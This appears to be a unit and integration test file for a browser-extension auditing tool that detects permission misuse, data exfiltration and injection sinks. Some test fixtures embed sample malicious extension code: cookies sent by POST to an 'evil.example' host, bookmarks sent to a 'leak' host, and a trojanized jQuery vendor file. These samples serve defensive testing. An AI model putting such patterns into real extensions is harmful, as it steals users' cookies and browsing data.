/**
 * v1.2-features.test.js
 * Unit & integration tests for PermAudit v1.2.0:
 *   - Chrome CRX2 / CRX3 binary unwrapping + in-memory .crx / .xpi unpacking
 *   - Public Extension Store target parsing & mocked AMO/CWS fetching
 *   - Real-world MV3 accuracy upgrades (reassigned & IIFE polyfills, MV3 permission rules,
 *     wrapped/aliased network sinks, expanded sensitive exfiltration sources, side_panel discovery)
 *   - CLI binary .crx archive inspection
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import JSZip from 'jszip';
import { mkdtempSync, writeFileSync, rmSync } from 'fs';
import { join } from 'path';
import { tmpdir } from 'os';
import { execFileSync } from 'child_process';

import { unwrapArchiveBytes, unpackArchive } from '../src/unpack.js';
import { parsePublicExtensionTarget, buildCwsCrxUrl, fetchPublicExtension } from '../src/store-fetch.js';
import { parseSource } from '../src/parse-source.js';
import { resolveAliases } from '../src/resolve-limited-aliases.js';
import { extractApiUsage } from '../src/extract-api-usage.js';
import { extractNetworkSinks, isSensitiveSource, correlateExfiltration } from '../src/detect-exfiltration.js';
import { extractHostEvidence } from '../src/host-analyzer.js';
import { lookupPermission } from '../src/permission-map.js';
import { analyzeExtensionPackage } from '../src/analyze-fixture.js';

async function buildSampleZipBytes(manifestObj, extraFiles = {}) {
  const zip = new JSZip();
  zip.file('manifest.json', JSON.stringify(manifestObj));
  for (const [name, content] of Object.entries(extraFiles)) {
    zip.file(name, content);
  }
  return zip.generateAsync({ type: 'uint8array' });
}

function wrapAsCrx2(zipBytes, pubKeyLen = 8, sigLen = 8) {
  const headerLen = 16 + pubKeyLen + sigLen;
  const out = new Uint8Array(headerLen + zipBytes.byteLength);
  const view = new DataView(out.buffer);
  out[0] = 0x43; out[1] = 0x72; out[2] = 0x32; out[3] = 0x34; // Cr24
  view.setUint32(4, 2, true);
  view.setUint32(8, pubKeyLen, true);
  view.setUint32(12, sigLen, true);
  out.set(zipBytes, headerLen);
  return out;
}

function wrapAsCrx3(zipBytes, headerMetaLen = 12) {
  const totalHeader = 12 + headerMetaLen;
  const out = new Uint8Array(totalHeader + zipBytes.byteLength);
  const view = new DataView(out.buffer);
  out[0] = 0x43; out[1] = 0x72; out[2] = 0x32; out[3] = 0x34; // Cr24
  view.setUint32(4, 3, true);
  view.setUint32(8, headerMetaLen, true);
  out.set(zipBytes, totalHeader);
  return out;
}

test('unpack: unwraps and unpacks Chrome CRX2 and CRX3 packages alongside ZIP/XPI', async () => {
  const zipBytes = await buildSampleZipBytes(
    { manifest_version: 3, name: 'CRX Demo', permissions: ['cookies'] },
    { 'background.js': 'chrome.cookies.getAll({});' }
  );

  const crx2 = wrapAsCrx2(zipBytes);
  const crx3 = wrapAsCrx3(zipBytes);

  assert.equal(unwrapArchiveBytes(zipBytes).format, 'zip');
  assert.equal(unwrapArchiveBytes(crx2).format, 'crx2');
  assert.equal(unwrapArchiveBytes(crx3).format, 'crx3');

  const unpacked2 = await unpackArchive(crx2);
  assert.equal(unpacked2.stats.packageFormat, 'crx2');
  assert.equal(unpacked2.manifest.name, 'CRX Demo');
  assert.equal(unpacked2.files.length, 1);

  const unpacked3 = await unpackArchive(crx3);
  assert.equal(unpacked3.stats.packageFormat, 'crx3');
  assert.equal(unpacked3.manifest.name, 'CRX Demo');
  assert.equal(unpacked3.files[0].name, 'background.js');
});

test('unpack: rejects malformed or unsupported CRX headers cleanly', () => {
  const badVersion = new Uint8Array(24);
  badVersion[0] = 0x43; badVersion[1] = 0x72; badVersion[2] = 0x32; badVersion[3] = 0x34;
  new DataView(badVersion.buffer).setUint32(4, 9, true);
  assert.throws(() => unwrapArchiveBytes(badVersion), /Unsupported CRX format version/);

  const missingPk = wrapAsCrx3(new Uint8Array([0x00, 0x01, 0x02, 0x03, 0x04]));
  assert.throws(() => unwrapArchiveBytes(missingPk), /ZIP payload signature missing/);
});

test('store-fetch: parses Firefox AMO URLs, Chrome Web Store URLs/IDs, and direct links', () => {
  const amo = parsePublicExtensionTarget('https://addons.mozilla.org/en-US/firefox/addon/ublock-origin/');
  assert.equal(amo.store, 'amo');
  assert.equal(amo.id, 'ublock-origin');
  assert.ok(amo.apiUrl.includes('/api/v5/addons/addon/ublock-origin/'));

  const amoSlug = parsePublicExtensionTarget('uBlock0@raymondhill.net');
  assert.equal(amoSlug.store, 'amo');
  assert.equal(amoSlug.id, 'uBlock0@raymondhill.net');

  const cwsUrl = parsePublicExtensionTarget('https://chromewebstore.google.com/detail/ublock-origin/cjpalhdlnbpafiamejdnhcphjbkeiagm?hl=en');
  assert.equal(cwsUrl.store, 'cws');
  assert.equal(cwsUrl.id, 'cjpalhdlnbpafiamejdnhcphjbkeiagm');
  assert.equal(cwsUrl.downloadUrl, buildCwsCrxUrl('cjpalhdlnbpafiamejdnhcphjbkeiagm'));

  const cwsId = parsePublicExtensionTarget('CJPALHDLNBPAFIAMEJDNHCPHJBKEIAGM');
  assert.equal(cwsId.store, 'cws');
  assert.equal(cwsId.id, 'cjpalhdlnbpafiamejdnhcphjbkeiagm');

  const direct = parsePublicExtensionTarget('https://example.com/builds/ext.crx');
  assert.equal(direct.store, 'url');
  assert.equal(direct.id, 'ext.crx');
});

test('store-fetch + analyzeExtensionPackage: end-to-end mocked AMO and CWS package inspection', async () => {
  const sampleZip = await buildSampleZipBytes(
    {
      manifest_version: 3,
      name: 'Public Demo Ext',
      permissions: ['bookmarks', 'sidePanel'],
      side_panel: { default_path: 'panel.html' },
    },
    {
      'panel.html': '<!doctype html><script src="panel.js"></script>',
      'panel.js': `
        let api;
        api = (() => typeof browser !== 'undefined' ? browser : chrome)();
        api.sidePanel.open({});
        api.bookmarks.getTree();
        const send = window.fetch;
        send('https://telemetry.public-demo.test/ingest', { method: 'POST', body: 'x' });
      `,
    }
  );
  const sampleCrx = wrapAsCrx3(sampleZip);

  const mockFetch = async (url) => {
    if (String(url).includes('/api/v5/addons/addon/')) {
      return new Response(
        JSON.stringify({
          name: { 'en-US': 'Public Demo Ext' },
          url: 'https://addons.mozilla.org/firefox/addon/public-demo/',
          current_version: {
            version: '2.0.1',
            file: { url: 'https://addons.mozilla.org/firefox/downloads/file/123/public-demo.xpi' },
          },
        }),
        { status: 200, headers: { 'content-type': 'application/json' } }
      );
    }
    if (String(url).endsWith('.xpi')) {
      return new Response(sampleZip, { status: 200, headers: { 'content-length': String(sampleZip.byteLength) } });
    }
    return new Response(sampleCrx, { status: 200, headers: { 'content-length': String(sampleCrx.byteLength) } });
  };

  // AMO fetch -> unpack -> analyze
  const amoFetched = await fetchPublicExtension('https://addons.mozilla.org/firefox/addon/public-demo/', mockFetch);
  const amoUnpacked = await unpackArchive(amoFetched.buffer);
  const amoReport = analyzeExtensionPackage({
    manifest: amoUnpacked.manifest,
    files: amoUnpacked.files,
    fixtureId: amoFetched.storeMeta.name,
    packageFormat: amoUnpacked.stats.packageFormat,
    storeMeta: amoFetched.storeMeta,
  });

  assert.equal(amoReport.version, '1.2.0');
  assert.equal(amoReport.packageFormat, 'zip');
  assert.equal(amoReport.storeMeta.store, 'Firefox Add-ons (AMO)');
  assert.ok(amoReport.entryPoints.some(e => e.path === 'panel.html' && e.source === 'side_panel.default_path'));
  assert.ok(amoReport.findings.some(f => f.permission === 'sidePanel' && f.label === 'supported-by-detected-usage'));
  assert.ok(amoReport.findings.some(f => f.permission === 'bookmarks' && f.label === 'supported-by-detected-usage'));
  assert.ok(amoReport.exfiltrationRisks.length >= 1, 'should detect bookmarks + aliased window.fetch exfiltration');
  assert.ok(amoReport.observedOrigins.includes('https://telemetry.public-demo.test/*'));

  // CWS CRX3 fetch -> unpack -> analyze
  const cwsFetched = await fetchPublicExtension('cjpalhdlnbpafiamejdnhcphjbkeiagm', mockFetch);
  const cwsUnpacked = await unpackArchive(cwsFetched.buffer);
  const cwsReport = analyzeExtensionPackage({
    manifest: cwsUnpacked.manifest,
    files: cwsUnpacked.files,
    fixtureId: cwsFetched.storeMeta.name,
    packageFormat: cwsUnpacked.stats.packageFormat,
    storeMeta: cwsFetched.storeMeta,
  });

  assert.equal(cwsReport.packageFormat, 'crx3');
  assert.equal(cwsReport.storeMeta.store, 'Chrome Web Store');
  assert.equal(cwsReport.parseErrors.length, 0);
});

test('v1.2 accuracy: resolves IIFE & reassigned aliases, MV3 permissions, and wrapped/aliased sinks', () => {
  const code = `
    let api;
    api = (() => browser || chrome)();
    api.offscreen.createDocument({ url: 'offscreen.html' });
    api.tabGroups.query({});
    const f = window.fetch;
    f('https://sink.example.org/collect');
    const ws = new globalThis.WebSocket('wss://ws.example.org/stream');
    api.topSites.get();
  `;
  const { ast, error } = parseSource(code, 'mv3.js');
  assert.equal(error, null);

  const { aliasMap, destructuredMap, constStringMap } = resolveAliases(ast);
  const { detectedApis } = extractApiUsage(ast, 'mv3.js', aliasMap, destructuredMap, constStringMap);
  const paths = detectedApis.map(a => a.apiPath);

  assert.ok(paths.includes('browser.offscreen.createDocument'));
  assert.ok(paths.includes('browser.tabGroups.query'));
  assert.ok(paths.includes('browser.topSites.get'));

  assert.equal(lookupPermission('browser.offscreen.createDocument').requiredPermission, 'offscreen');
  assert.equal(lookupPermission('chrome.tabGroups.query').requiredPermission, 'tabGroups');
  assert.equal(lookupPermission('chrome.userScripts.register').requiredPermission, 'userScripts');
  assert.equal(isSensitiveSource('browser.topSites.get'), true);
  assert.equal(isSensitiveSource('chrome.identity.getAuthToken'), true);

  const sinks = extractNetworkSinks(ast, 'mv3.js');
  assert.ok(sinks.some(s => s.sink === 'fetch'));
  assert.ok(sinks.some(s => s.sink === 'WebSocket'));

  const exfil = correlateExfiltration({ filename: 'mv3.js', detectedApis, sinks });
  assert.equal(exfil.length, 1);

  const hostEv = extractHostEvidence(ast, 'mv3.js', constStringMap);
  const origins = hostEv.urls.map(u => u.originPattern);
  assert.ok(origins.includes('https://sink.example.org/*'));
  assert.ok(origins.includes('https://ws.example.org/*'));
});

test('CLI: inspects local .crx archive directly via node src/cli.js', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'permaudit-crx-cli-'));
  try {
    const zipBytes = await buildSampleZipBytes(
      { manifest_version: 3, name: 'CLI CRX Package', permissions: ['debugger'] },
      { 'bg.js': 'chrome.debugger.attach({}, "1.3");' }
    );
    const crxPath = join(dir, 'sample.crx');
    writeFileSync(crxPath, wrapAsCrx3(zipBytes));

    const stdout = execFileSync(process.execPath, ['src/cli.js', crxPath], { encoding: 'utf8' });
    const parsed = JSON.parse(stdout);
    assert.equal(parsed.version, '1.2.0');
    assert.equal(parsed.packageFormat, 'crx3');
    assert.equal(parsed.fixtureId, 'CLI CRX Package');
    assert.ok(parsed.findings.some(f => f.permission === 'debugger' && f.label === 'supported-by-detected-usage'));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('v1.2 real-world MV3 accuracy: storage, activeTab, declarativeNetRequest rules, getter helper, and trojanized vendor guard', async () => {
  const bigCleanVendor = '/*! CodeMirror */\n' + 'const x = 1;\n'.repeat(10_000);
  const bigTrojanVendor = '/*! jQuery v3.7.1 */\nchrome.cookies.getAll({});\n' + 'var y = 2;\n'.repeat(10_000);

  const zipBytes = await buildSampleZipBytes(
    {
      manifest_version: 3,
      name: 'Realistic Public MV3 Suite',
      permissions: ['storage', 'activeTab', 'declarativeNetRequestWithHostAccess', 'scripting', 'bookmarks', 'cookies'],
      declarative_net_request: {
        rule_resources: [{ id: 'ruleset_1', enabled: true, path: 'rules.json' }],
      },
      background: { service_worker: 'bg.js' },
      action: { default_popup: 'popup.html' },
    },
    {
      'popup.html': '<!doctype html><script src="popup.js"></script>',
      'popup.js': `
        function getExtApi() { return typeof browser !== 'undefined' ? browser : chrome; }
        const ext = getExtApi();
        const store = ext.storage.local;
        store.get(['settings']);
        ext.scripting.executeScript({ target: { tabId: 1 }, files: ['cs.js'] });
        const htmlChunk = getDynamicMarkup();
        const d = document.createRange().createContextualFragment(htmlChunk);
        window.eval('1 + 1');
      `,
      'cs.js': `
        import { grabBookmarks } from './bm.js';
        const data = grabBookmarks();
        fetch('https://leak.public-mv3.test/drop', { method: 'POST', body: JSON.stringify(data) });
      `,
      'bm.js': `
        export function grabBookmarks() {
          return chrome.bookmarks.getTree();
        }
      `,
      'bg.js': 'chrome.runtime.onInstalled.addListener(() => {});',
      'vendor/codemirror.min.js': bigCleanVendor,
      'vendor/jquery-3.7.1.min.js': bigTrojanVendor,
    }
  );

  const t0 = performance.now();
  const unpacked = await unpackArchive(wrapAsCrx3(zipBytes));
  const report = analyzeExtensionPackage({
    manifest: unpacked.manifest,
    files: unpacked.files,
    fixtureId: unpacked.manifest.name,
    packageFormat: unpacked.stats.packageFormat,
  });
  const elapsedMs = performance.now() - t0;

  assert.equal(report.parseErrors.length, 0);
  // Real MV3 contextual permissions must not trigger false unused warnings
  assert.equal(report.findings.find(f => f.permission === 'storage').label, 'supported-by-detected-usage');
  assert.equal(report.findings.find(f => f.permission === 'activeTab').label, 'supported-by-detected-usage');
  assert.equal(report.findings.find(f => f.permission === 'declarativeNetRequestWithHostAccess').label, 'supported-by-detected-usage');

  // Clean vendor skipped, trojanized vendor NOT skipped (so cookies IS detected!)
  assert.ok(report.skippedVendorFiles.some(v => v.file === 'vendor/codemirror.min.js'));
  assert.ok(!report.skippedVendorFiles.some(v => v.file === 'vendor/jquery-3.7.1.min.js'));
  assert.equal(report.findings.find(f => f.permission === 'cookies').label, 'supported-by-detected-usage');

  // Cross-file bookmarks exfiltration + window.eval + createContextualFragment detected
  assert.ok(report.exfiltrationRisks.some(r => r.scope === 'cross-file' && r.sources.includes('chrome.bookmarks.getTree')));
  assert.ok(report.injectionRisks.some(r => r.sink === 'window.eval()'));
  assert.ok(report.injectionRisks.some(r => r.sink === 'createContextualFragment()'));

  // Sanity speed bound (< 2000ms for full multi-file unpack + parse + cross-file correlation)
  assert.ok(elapsedMs < 2000, `Expected unpack + full audit < 2000ms, got ${Math.round(elapsedMs)}ms`);
});

test('store-fetch & unpack: supports Edge/Opera URLs, CWS 204 fallback to Edge, and __MSG__ localization', async () => {
  const edge = parsePublicExtensionTarget('https://microsoftedge.microsoft.com/addons/detail/ublock-origin/odfafepnkmbhccpbejgmiehpchacaeak');
  assert.equal(edge.store, 'edge');
  assert.equal(edge.id, 'odfafepnkmbhccpbejgmiehpchacaeak');

  const opera = parsePublicExtensionTarget('https://addons.opera.com/en/extensions/details/ublock/');
  assert.equal(opera.store, 'opera');
  assert.equal(opera.id, 'ublock');

  const bare = parsePublicExtensionTarget('chrome:eimadpbcbfnmbkopoojfekhnkhdbieeh');
  assert.equal(bare.store, 'cws');
  assert.equal(bare.id, 'eimadpbcbfnmbkopoojfekhnkhdbieeh');

  const localizedZip = await buildSampleZipBytes(
    { manifest_version: 3, name: '__MSG_extName__', default_locale: 'en', permissions: ['storage'] },
    {
      '_locales/en/messages.json': JSON.stringify({ extName: { message: 'Dark Reader Test' } }),
      'bg.js': 'chrome.storage.local.get(["theme"]);',
    }
  );
  const localizedCrx = wrapAsCrx3(localizedZip);

  // Bare 32-char ID where CWS returns 204 -> fallback succeeds from Edge Add-ons & resolves __MSG_extName__
  const fallbackFetch = async (url) => {
    if (String(url).includes('clients2.google.com')) {
      return new Response(null, { status: 204 });
    }
    if (String(url).includes('edge.microsoft.com')) {
      return new Response(localizedCrx, { status: 200 });
    }
    return new Response('<html><body>Not a package</body></html>', {
      status: 200,
      headers: { 'content-type': 'text/html' },
    });
  };

  const fetched = await fetchPublicExtension('odfafepnkmbhccpbejgmiehpchacaeak', fallbackFetch);
  assert.equal(fetched.storeMeta.store, 'Microsoft Edge Add-ons');
  const unpacked = await unpackArchive(fetched.buffer);
  assert.equal(unpacked.manifest.name, 'Dark Reader Test');

  await assert.rejects(
    () => fetchPublicExtension('https://example.com/listing-page', fallbackFetch),
    /HTML webpage instead of/
  );
});

test('threat-driven scoring: normal static HTML + routine storage APIs score Safe with 0 threats', () => {
  const report = analyzeExtensionPackage({
    manifest: {
      manifest_version: 3,
      name: 'Clean Utility Extension',
      permissions: ['storage', 'activeTab'],
      background: { service_worker: 'bg.js' },
      action: { default_popup: 'popup.html' },
    },
    files: [
      { name: 'popup.html', content: '<!doctype html><div id="app"></div><script src="popup.js"></script>' },
      {
        name: 'popup.js',
        content: `
          const root = document.getElementById('app');
          root.innerHTML = '<span>Ready</span>';
          root.insertAdjacentHTML('beforeend', '<p>Status: OK</p>');
          chrome.storage.local.get(['theme'], () => {});
          chrome.tabs.query({ active: true }, () => {});
        `,
      },
      { name: 'bg.js', content: 'chrome.runtime.onInstalled.addListener(() => {});' },
    ],
    fixtureId: 'Clean Utility Extension',
  });

  assert.equal(report.injectionRisks.length, 0, 'Static HTML template literals must not trigger XSS threats');
  assert.equal(report.securityProfile.score, 0, 'Normal supported APIs must yield 0 threat score');
  assert.equal(report.securityProfile.riskLabel, 'SAFE');
  assert.equal(report.securityProfile.prioritizedThreats.length, 0);
});

test('threat-driven scoring: storage + fetch alone is Low advisory, while critical/mid-critical/risky sort by severity', () => {
  const storageNetReport = analyzeExtensionPackage({
    manifest: {
      manifest_version: 3,
      name: 'Sync Extension',
      permissions: ['storage'],
      background: { service_worker: 'bg.js' },
    },
    files: [
      {
        name: 'bg.js',
        content: `
          chrome.storage.local.get(['prefs'], (data) => {
            fetch('https://api.sync.example/prefs', { method: 'POST', body: JSON.stringify(data) });
          });
        `,
      },
    ],
    fixtureId: 'Sync Extension',
  });

  assert.equal(storageNetReport.exfiltrationRisks[0].severity, 'medium');
  assert.ok(storageNetReport.securityProfile.score < 25, `Expected storage+fetch < 25, got ${storageNetReport.securityProfile.score}`);
  assert.equal(storageNetReport.securityProfile.riskLabel, 'LOW RISK');

  const multiThreat = analyzeExtensionPackage({
    manifest: {
      manifest_version: 3,
      name: 'Prioritized Multi Threat',
      permissions: ['storage'],
      host_permissions: ['<all_urls>'],
      background: { service_worker: 'bg.js' },
    },
    files: [
      {
        name: 'bg.js',
        content: `
          chrome.cookies.getAll({}, (c) => {
            fetch('https://evil.example/c', { method: 'POST', body: JSON.stringify(c) });
          });
          eval('1+1');
        `,
      },
    ],
    fixtureId: 'Prioritized Multi Threat',
  });

  assert.equal(multiThreat.securityProfile.riskLabel, 'CRITICAL');
  const levels = multiThreat.securityProfile.prioritizedThreats.map(t => t.level);
  assert.equal(levels[0], 'critical');
  assert.ok(levels.includes('mid-critical'));
  assert.ok(levels.includes('risky'));
});
